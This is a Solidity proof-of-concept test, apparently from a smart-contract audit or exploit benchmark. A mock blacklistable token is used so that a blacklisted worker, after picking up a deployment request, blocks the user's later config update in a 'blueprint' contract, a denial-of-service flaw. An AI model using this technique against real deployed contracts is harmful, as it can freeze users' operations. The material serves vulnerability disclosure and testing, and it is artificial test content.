// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract BlacklistToken_9120_L05_r2 {
    mapping(address => uint256) private _balances;
    mapping(address => mapping(address => uint256)) private _allowances;
    mapping(address => bool) public blacklisted;
    uint256 private _totalSupply;

    function mint(address to, uint256 amount) external {
        _balances[to] += amount;
        _totalSupply += amount;
    }

    function setBlacklisted(address a, bool b) external {
        blacklisted[a] = b;
    }

    function totalSupply() external view returns (uint256) {
        return _totalSupply;
    }

    function balanceOf(address a) external view returns (uint256) {
        return _balances[a];
    }

    function allowance(address o, address s) external view returns (uint256) {
        return _allowances[o][s];
    }

    function approve(address s, uint256 a) external returns (bool) {
        _allowances[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        require(!blacklisted[msg.sender] && !blacklisted[to], "blacklisted");
        _balances[msg.sender] -= a;
        _balances[to] += a;
        return true;
    }

    function transferFrom(address from, address to, uint256 a) external returns (bool) {
        require(!blacklisted[from] && !blacklisted[to], "blacklisted");
        require(_allowances[from][msg.sender] >= a, "allowance");
        _allowances[from][msg.sender] -= a;
        _balances[from] -= a;
        _balances[to] += a;
        return true;
    }
}

contract Exploit_9120_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        BlacklistToken_9120_L05_r2 token = new BlacklistToken_9120_L05_r2();
        address user = address(0xBEEF);
        address goodWorker = address(0x1111);
        address badWorker = address(0xCAFE);

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(token), 100e18);

        token.mint(user, 1000e18);
        vm.prank(user);
        token.approve(address(blueprint), type(uint256).max);

        // Request A: good worker picks up, update succeeds (probe 1).
        bytes32 pidA = keccak256("project-A");
        vm.prank(user);
        blueprint.createAgentWithToken(pidA, "proposalA", address(0), "url", address(token));
        bytes32 reqA = blueprint.getLatestDeploymentRequestID(user);
        vm.prank(goodWorker);
        blueprint.submitDeploymentRequest(pidA, reqA);

        bytes memory dataA = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(token), pidA, reqA, "configA"
        );
        vm.prank(user);
        (bool okBefore, ) = _probe("updateConfig", address(blueprint), dataA);
        assertTrue(okBefore, "legit update should succeed before attack");

        // Request B: blacklisted worker picks up (attack).
        bytes32 pidB = keccak256("project-B");
        vm.prank(user);
        blueprint.createAgentWithToken(pidB, "proposalB", address(0), "url", address(token));
        bytes32 reqB = blueprint.getLatestDeploymentRequestID(user);

        token.setBlacklisted(badWorker, true);
        _attacker(badWorker);
        vm.prank(badWorker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // Probe 2: update for request B should now fail.
        bytes memory dataB = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(token), pidB, reqB, "configB"
        );
        vm.prank(user);
        (bool okAfter, ) = _probe("updateConfig", address(blueprint), dataB);
        assertFalse(okAfter, "blacklisted worker should block update");
    }
}
